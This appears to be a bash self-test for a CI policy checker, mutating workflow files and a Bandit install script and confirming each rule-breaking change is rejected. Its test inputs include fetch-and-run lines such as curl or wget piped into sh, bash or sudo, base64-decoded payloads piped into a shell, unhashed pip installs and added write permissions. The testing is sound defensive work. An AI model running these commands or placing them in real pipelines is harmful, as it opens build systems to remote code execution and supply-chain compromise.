#!/usr/bin/env bash
# Self-test for release-check's policy script: runs its exact `run:` text on
# the repository as is (must pass), then on copies with one rule broken each
# (must fail with that rule's fixed message).
#
# Usage: bash tests/release-check-selftest.sh   (from the repository root)
set -uo pipefail
here="$(cd "$(dirname "$0")" && pwd)"
repo="$(dirname "${here}")"
# shellcheck source=tests/lib.sh
source "${here}/lib.sh"
T="$(mktemp -d)"
trap 'rm -rf "${T}"' EXIT
yq -e '.jobs.policy.steps[] | select(.name == "Policy checks") | .run' "${repo}/.github/workflows/release-check.yml" \
  > "${T}/policy.sh" || { echo "policy step not found"; exit 1; }

n=0
# mutate <name> <expected message fragment> <program>: copies the repository,
# runs <program> (bash) in the copy, then the policy script there.
mutate() {
  local name="$1" want="$2" prog="$3"
  n=$((n + 1))
  local d="${T}/m${n}"
  mkdir -p "${d}"
  tar --exclude=./.git -C "${repo}" -cf - . | tar -xf - -C "${d}"
  (cd "${d}" && bash -c "${prog}") || { flunk "${name}: mutation did not apply"; return; }
  if [[ -n "${prog}" ]] && diff -rq --exclude=.git "${repo}" "${d}" > /dev/null; then
    flunk "${name}: mutation changed nothing"
    return
  fi
  mkdir -p "${d}.rt"
  (cd "${d}" && RUNNER_TEMP="${d}.rt" bash "${T}/policy.sh") > "${d}.log" 2>&1
  local rc=$?
  if [[ -z "${want}" ]]; then
    if [[ "${rc}" -eq 0 ]]; then pass "${name}"; else flunk "${name}"; sed 's/^/#   /' "${d}.log" | tail -n 5; fi
  elif [[ "${rc}" -ne 0 ]] && grep -qF -- "${want}" "${d}.log"; then
    pass "${name}"
  else
    flunk "${name} (exit ${rc})"
    sed 's/^/#   /' "${d}.log" | tail -n 5
  fi
}
scan=.github/workflows/scan.yml
mutate "unmodified repository passes" "" ""
mutate "Opengrep pin off engines.json" "Opengrep pin must equal the engines.json" \
  "sed -i 's/\"46e8133cc490f9f50518061590ce2f6be5a08afaeda034471c0ceda4b3899808\"/\"56e8133cc490f9f50518061590ce2f6be5a08afaeda034471c0ceda4b3899808\"/' ${scan}"
mutate "rules URL off github.com" "exactly two URLs" \
  "sed -i 's|https://github.com/Protevix-Infosec/verifix-actions/releases|https://example.com/Protevix-Infosec/verifix-actions/releases|' ${scan}"
mutate "Opengrep URL from another repository" "exactly two URLs" \
  "sed -i 's|https://github.com/opengrep/opengrep/releases|https://github.com/someone/opengrep/releases|' ${scan}"
mutate "a pin that is not a literal" "literal SHA-256" \
  "sed -i 's/\"7fca7bad40aa981e4b502f60c0c88a7179cd2b6fb7b990a19afdbb368b5e30a5\"/\"\${RULES_PIN}\"/' ${scan}"
mutate "a chmod before the hash check" "hash check must come before any chmod or tar" \
  "sed -i 's/^          RULE_ID_RE=.*/&\n          chmod 0755 \"\${RUNNER_TEMP}\"/' ${scan}"
mutate "a tar before the hash check" "hash check must come before any chmod or tar" \
  "sed -i 's/^          RULE_ID_RE=.*/&\n          tar -tf \"\${RUNNER_TEMP}\/x.tar\"/' ${scan}"
mutate "a download in the scan step" "only the fetch step may download" \
  "sed -i 's/^          MAX_FINDINGS=50000$/&\n          curl -sS -o \/dev\/null \"\${RUNNER_TEMP}\"/' ${scan}"
mutate "a third URL in the scan step" "a URL appears outside" \
  "sed -i 's/^          MAX_FINDINGS=50000$/&\n          echo https:\/\/github.com\/x\/y/' ${scan}"
mutate "a third fetch_verified call" "exactly two fetch_verified calls" \
  "sed -i 's/^          install_opengrep \"\${RUNNER_TEMP}\/verifix-engine\/opengrep\"$/&\n          fetch_verified x y z w v/' ${scan}"
mutate "id-token in the scan job" "permissions must be exactly" \
  "sed -i '0,/^      contents: read$/s//      contents: read\n      id-token: write/' ${scan}"
mutate "an expression inside a run script" "contains an expression" \
  "sed -i 's/^          MAX_FINDINGS=50000$/          MAX_FINDINGS=\"\${{ inputs.commit_sha }}\"/' ${scan}"
mutate "platform gate not first" "first step must be the platform gate" \
  "sed -i 's/^        id: platform$/        id: gate/' ${scan}"
mutate "scan timeout changed" "timeout-minutes must stay 37" \
  "sed -i \"s/&& 37 || 22 }}/\\&\\& 37 || 30 }}/\" ${scan}"
mutate "report timeout changed" "timeout-minutes must stay 8" \
  "sed -i 's/^    timeout-minutes: 8$/    timeout-minutes: 9/' ${scan}"
mutate "scan concurrency cancels" "concurrency must stay" \
  "sed -i '0,/cancel-in-progress: false/s//cancel-in-progress: true/' ${scan}"
mutate "a checkout in the report job" "never check out code" \
  "sed -i 's/^      - name: Download results artifact$/      - name: Sneaky checkout\n        uses: actions\/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n\n&/' ${scan}"
mutate "a fixtures job with write permission" "permissions must be exactly" \
  "sed -i '0,/^      contents: read$/s//      contents: write/' .github/workflows/fixtures.yml"
mutate "a third-party action" "uses must be actions/" \
  "sed -i '0,/uses: actions\/checkout@/s//uses: someone\/checkout@/' ${scan}"
mutate "an action pinned by tag" "uses must be actions/" \
  "sed -i '0,/uses: actions\/checkout@[0-9a-f]*/s//uses: actions\/checkout@v7/' ${scan}"
mutate "contents write in the scan job" "permissions must be exactly" \
  "sed -i '0,/^      contents: read$/s//      contents: write/' ${scan}"
mutate "report concurrency changed" "concurrency must stay" \
  "sed -i 's/^      group: verifix-report-.*/      group: verifix-report/' ${scan}"
# AC-3: a failed fetch must stop the job, so no step may carry on past it.
mutate "a fetch step that may fail" "a step has an unexpected key" \
  "sed -i 's/^        id: fetch$/&\n        continue-on-error: true/' ${scan}"
mutate "a scan step that runs after a failure" "a step has an unexpected key" \
  "sed -i 's/^        id: scan$/&\n        if: always()/' ${scan}"
# RC2-a: installers and downloads outside the exact expected commands, pipes
# into a shell, unknown files, and Bandit in a scan job.
fixtures=.github/workflows/fixtures.yml
bandit=verify/bandit/bandit.sh
extra="outside the expected commands"
changed="an expected install or download command was changed"
unknown="only limits.json, bandit/bandit.ini and bandit/bandit.sh are expected"
# add <file> <command>: adds a line to the first run script of a workflow
# that has "set -euo pipefail". Used inside the mutation programs.
export ADD='add() { L="$2" perl -0pi -e "s/( +)set -euo pipefail\n/\$1set -euo pipefail\n\$1\$ENV{L}\n/" "$1"; }'
mutate "an unhashed pip install in a workflow" "${extra}" \
  "eval \"\${ADD}\"; add ${fixtures} 'pip install bandit==1.9.4'"
mutate "an unhashed python -m pip install over two lines" "${extra}" \
  "eval \"\${ADD}\"; add ${fixtures} 'python3 -m pip \\'\$'\n''            install --only-binary=:all: -r x.txt'"
mutate "hashes on another command of the same line" "${extra}" \
  "eval \"\${ADD}\"; add ${fixtures} 'pip install x; echo --require-hashes --only-binary=:all:'"
mutate "the Bandit script without --require-hashes" "${changed}" "sed -i 's/ --require-hashes / /' ${bandit}"
mutate "the Bandit script without --only-binary" "${changed}" "sed -i 's/ --only-binary=:all: / /' ${bandit}"
mutate "the Bandit script with --only-binary for one package" "${changed}" \
  "sed -i 's/ --only-binary=:all: / --only-binary=pyyaml /' ${bandit}"
mutate "even a hashed pip install in fixtures.yml, which is not on the list" "${extra}" \
  "eval \"\${ADD}\"; add ${fixtures} 'pip install --require-hashes --only-binary=:all: -r x.txt'"
mutate "another Python installer" "${extra}" \
  "eval \"\${ADD}\"; add ${fixtures} 'pipx install bandit'"
mutate "curl piped to sh" "${extra}" "eval \"\${ADD}\"; add ${fixtures} 'curl -fsSL https://example.com/i.sh | sh'"
mutate "curl piped to sudo bash over two lines" "${extra}" \
  "eval \"\${ADD}\"; add ${fixtures} 'curl -fsSL https://example.com/i.sh \\'\$'\n''            | sudo /bin/bash -s -- x'"
mutate "bash reading a download" "${extra}" "eval \"\${ADD}\"; add ${fixtures} 'bash <(curl -fsSL https://example.com/i.sh)'"
mutate "sh -c with a download" "${extra}" "eval \"\${ADD}\"; add ${fixtures} 'sh -c \"\$(curl -fsSL https://example.com/i.sh)\"'"
mutate "a download piped to a shell in the Bandit script" "${extra}" \
  "echo 'wget -qO- https://example.com/i.sh | bash' >> ${bandit}"
mutate "another script under verify/ with an unhashed install" "${unknown}" \
  "echo 'pip3 download x' > verify/other.sh"
mutate "a link under verify/" "${unknown}" "ln -s bandit/bandit.sh verify/link.sh"
for tool in uvx easy_install conda poetry; do
  mutate "another Python installer: ${tool}" "${extra}" "echo '${tool} x' >> ${bandit}"
done
mutate "a download piped to python" "${extra}" "echo 'curl -fsSL https://example.com/i.py | python3 -' >> ${bandit}"
mutate "source reading a download" "${extra}" "echo 'source <(curl -fsSL https://example.com/i.sh)' >> ${bandit}"
mutate "a whole-line comment about curl | sh passes" "" "echo '# never: curl x | sh' >> ${bandit}"
# Each line is appended to the Bandit script, to a workflow script, or both.
n_line=0
while IFS= read -r line; do
  n_line=$((n_line + 1))
  export LINE="${line//<NL>/$'\n'}"
  mutate "refused in verify/ (${n_line}): ${line}" "${extra}" "printf '%s\n' \"\${LINE}\" >> ${bandit}"
  export LINE="${line//<NL>/$'\n'          }"
  mutate "refused in a workflow (${n_line}): ${line}" "${extra}" "eval \"\${ADD}\"; add ${fixtures} \"\${LINE}\""
done << 'LINES'
python3 -mpip install bandit
/usr/bin/python3 -mpip install x
pip install x # --require-hashes --only-binary=:all:
pip install --require-hashes --only-binary=:all: --no-binary=:all: -r x
P=pip; $P install x
curl U | sh; true
(curl U | sh)
x="$(curl U | bash)"
curl U | bash>/dev/null
curl U|sh&&true
curl U |<NL>sh
curl U | sudo -E sh
curl U | sudo -E bash -
curl U | xargs -0 sh -c
curl -o i.sh U && sh i.sh
echo "<NL># $(curl U | sh)"
LINES
check "all 16 lines were tried" test "${n_line}" -eq 16
# The same for pipes into a shell or an interpreter, without a download word.
piped="a pipe into a shell or an interpreter"
n_line=0
while IFS= read -r line; do
  n_line=$((n_line + 1))
  export LINE="${line//<NL>/$'\n'}"
  mutate "pipe refused in verify/ (${n_line}): ${line}" "${piped}" "printf '%s\n' \"\${LINE}\" >> ${bandit}"
  export LINE="${line//<NL>/$'\n'          }"
  mutate "pipe refused in a workflow (${n_line}): ${line}" "${piped}" "eval \"\${ADD}\"; add ${fixtures} \"\${LINE}\""
done << 'LINES'
base64 -d x | bash
cat x | sh
gh api x | base64 -d | sh
cat x|sh&&true
(cat x | /bin/sh)
cat x |& bash -s -- y
cat x |<NL>  sh
cat x | \<NL>  sh
cat x | # note<NL>  sh
cat x | sudo -E A=b bash -
cat x | xargs -0 sh -c
cat x | { sh; }
cat x | "bash"
cat x | "${SHELL}"
cat x | tee >(sh)
cat x | python3 -
cat x | python3.12
cat x | perl
cat x | node
cat x | . /dev/stdin
LINES
check "all 20 pipes were tried" test "${n_line}" -eq 20
mutate "a pipe into a shell in the scan job" "scan.yml: ${piped}" "eval \"\${ADD}\"; add ${scan} 'cat x | sh'"
mutate "a pipe into a shell in release-check's lint step" "release-check.yml: ${piped}" \
  "sed -i 's/^          lint_dir=.*/&\n          cat x | sh/' .github/workflows/release-check.yml"
export LINE='cat x | sort || sh y; grep -E "a|b" run.sh | wc -l; cat bash | jq . > x.sh'
mutate "other pipes, and a shell that is not piped into, pass" "" "printf '%s\n' \"\${LINE}\" >> ${bandit}"
mutate "PIPESTATUS passes" "" "echo 'rc=\"\${PIPESTATUS[0]}\"' >> ${bandit}"
for line in 'pdm add x' 'mamba install x' 'micromamba install x' 'python3 setup.py install'; do
  export LINE="${line}"
  mutate "another Python installer: ${line}" "${extra}" "printf '%s\n' \"\${LINE}\" >> ${bandit}"
done
mutate "pip-audit in the scan job" "must not use Bandit or pip" "eval \"\${ADD}\"; add ${scan} 'pip-audit -r x'"
mutate "a shell comment about pip in the scan job" "must not use Bandit or pip" \
  "eval \"\${ADD}\"; add ${scan} '# no pip here'"
# A comment line with one of these may end a string or run something, so it is
# not taken for a plain comment.
for c in '"' "'" '`' '$' '\'; do
  export LINE="# ${c} curl U"
  mutate "a comment line with ${c} and curl" "${extra}" "printf '%s\n' \"\${LINE}\" >> ${bandit}"
done
mutate "an installer name in capitals" "${extra}" "echo 'PIP install x' >> ${bandit}"
mutate "a download name only in an env key" "${extra}" \
  "sed -i '0,/^        run: bash tests\/unit.sh\$/s//        env:\n          CURL_HOME: x\n&/' ${fixtures}"
mutate "a script under verify/ without a suffix" "${unknown}" "echo 'pip install x' > verify/bandit/setup"
mutate "a Python file under verify/" "${unknown}" "echo 'x = 1' > verify/bandit/helper.py"
mutate "a hidden file under verify/" "${unknown}" "echo x > verify/.hidden"
mutate "the Bandit script replaced by a link" "${unknown}" "mv ${bandit} b.sh; ln -s ../../b.sh ${bandit}"
mutate "no limits.json" "${unknown}" "rm verify/limits.json"
mutate "limits.json replaced by a link" "${unknown}" "mv verify/limits.json l.json; ln -s ../l.json verify/limits.json"
mutate "a download word in limits.json" "${extra}" "echo '{\"curl\": 1}' > verify/limits.json"
mutate "no verify/ directory" "verify/: cannot be listed" "rm -r verify"
mutate "an expected install command repeated" "${changed}" \
  "sed -n '/pip check --isolated/,/lock_incomplete/p' ${bandit} > l; cat l >> ${bandit}; rm l"
mutate "an option added inside the expected install command" "${changed}" \
  "sed -i 's/^    -r \"\${lock}\")/    --no-binary=:all:&/' ${bandit}"
mutate "another package index in the Bandit script" "${changed}" "sed -i 's|https://pypi.org/simple/|https://example.com/simple/|' ${bandit}"
mutate "pip configuration files allowed in the Bandit script" "${changed}" "sed -i 's| PIP_CONFIG_FILE=/dev/null | |' ${bandit}"
mutate "scan.yml's download without its size limit" "${changed}" "sed -i '/--max-filesize/s/--max-filesize \"\${max_bytes}\" //' ${scan}"
mutate "a second download in scan.yml's fetch step" "scan.yml: pip, another installer" \
  "sed -i 's/^          OPENGREP_MAX_BYTES=157286400\$/&\n          curl -o x \"\${RUNNER_TEMP}\"/' ${scan}"
mutate "a download in the report job" "scan.yml: pip, another installer" \
  "sed -i 's/^            unset token_json\$/&\n            curl -sS \"\${x}\" | sh/' ${scan}"
mutate "a download in release-check's lint step" "release-check.yml: pip, another installer" \
  "sed -i 's/^          lint_dir=.*/&\n          curl U | sh/' .github/workflows/release-check.yml"
mutate "a second step named Policy checks" "exactly one step may be named" \
  "sed -i 's/^      - name: actionlint\$/      - name: Policy checks/' .github/workflows/release-check.yml"
mutate "an installer name in a step's env" "${extra}" \
  "sed -i '0,/^        run: bash tests\/unit.sh\$/s//        env:\n          P: pip\n        run: \$P install x/' ${fixtures}"
mutate "words that only look like pip pass" "" "echo 'set -o pipefail # a pipe, pipes, piped, piping, a pipeline' >> ${bandit}"
mutate "an action pinned by tag in fixtures.yml" "uses must be actions/" \
  "sed -i '0,/uses: actions\/checkout@[0-9a-f]*/s//uses: actions\/checkout@v7/' ${fixtures}"
mutate "an action with a short SHA in fixtures.yml" "uses must be actions/" \
  "sed -i '0,/uses: actions\/checkout@[0-9a-f]*/s//uses: actions\/checkout@3d3c42e/' ${fixtures}"
mutate "another workflow file" "unexpected file in .github/workflows" "cp ${fixtures} .github/workflows/other.yaml"
mutate "a local action" "unexpected file in .github/workflows" "mkdir -p .github/actions/x; echo 'name: x' > .github/actions/x/action.yml"
mutate "Bandit in the scan job" "must not use Bandit or pip" \
  "eval \"\${ADD}\"; add ${scan} 'bash verify/bandit/bandit.sh install'"
mutate "a hashed pip install in the scan job" "must not use Bandit or pip" \
  "eval \"\${ADD}\"; add ${scan} 'pip install --require-hashes --only-binary=:all: -r x.txt'"
mutate "a Bandit step name in the scan job" "must not use Bandit or pip" \
  "sed -i 's/^      - name: Validate inputs$/      - name: Validate BANDIT inputs/' ${scan}"
mutate "a comment about Bandit in scan.yml passes" "" "sed -i '1s/^/# Bandit is not used here.\n/' ${scan}"
finish
